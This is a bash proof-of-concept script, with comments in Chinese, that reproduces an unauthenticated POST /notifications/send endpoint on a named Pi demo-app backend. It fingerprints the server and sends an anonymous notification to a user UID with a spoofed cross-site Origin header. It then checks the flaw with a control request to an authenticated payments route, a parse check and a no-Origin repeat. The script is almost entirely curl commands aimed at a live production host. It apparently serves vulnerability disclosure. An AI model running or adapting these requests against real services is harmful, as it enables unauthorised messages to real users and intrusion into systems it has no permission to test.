#!/usr/bin/env bash
# Pi demo-app 后端 POST /notifications/send 未鉴权 —— 复现脚本
# 用法: bash minepi_demoapp_notifications_send_unauth.sh
# 说明: 本主机在部分环境下直连 443 超时，脚本默认走环境代理（http_proxy/https_proxy）。
#       若代理导致假阴性，可 export NO_PROXY='' 后再试 --noproxy '*'。

BASE='https://backend.demo-app.minepi.com'
UA='Mozilla/5.0'

echo '=== [0] 后端定型 ==='
curl -sS -i -m 20 -A "$UA" "$BASE/" | sed -n '1,12p'

echo
echo '=== [1] 核心: 匿名 + 跨站 Origin 提交通知 ==='
curl -sS -i -m 20 -A "$UA" -X POST "$BASE/notifications/send" \
  -H 'Content-Type: application/json' \
  -H 'Origin: https://evil.example' \
  --data '{"notifications":[{"title":"probe","body":"probe","user_uid":"12345","subroute":"/shop"}]}'
echo
# 命中判据: HTTP/1.1 200 + {"success":true,"quota_exceeded_user_uids":[],"recipient_limit_exceeded_user_uids":[],"delivered_notifications":[]}

echo
echo '=== [2] 负控: 同应用需登录的业务路由 ==='
curl -sS -i -m 20 -A "$UA" -X POST "$BASE/payments/approve" \
  -H 'Content-Type: application/json' \
  --data '{"paymentId":"11111111-2222-3333-4444-555555555555"}'
echo
# 期望 401 {"error":"unauthorized","message":"User needs to sign in first"}

echo
echo '=== [3] 证明服务端解析了 notifications 数组 ==='
curl -sS -i -m 20 -A "$UA" -X POST "$BASE/notifications/send" \
  -H 'Content-Type: application/json' \
  --data '{"notifications":[]}'
echo
# 期望 400 {"message":"notifications array is required"}

echo
echo '=== [4] 不带 Origin 对照 (同样应 200) ==='
curl -sS -o /dev/null -w 'no-origin status=%{http_code}\n' -m 20 -A "$UA" \
  -X POST "$BASE/notifications/send" \
  -H 'Content-Type: application/json' \
  --data '{"notifications":[{"title":"probe2","body":"probe2","user_uid":"12345","subroute":"/shop"}]}'
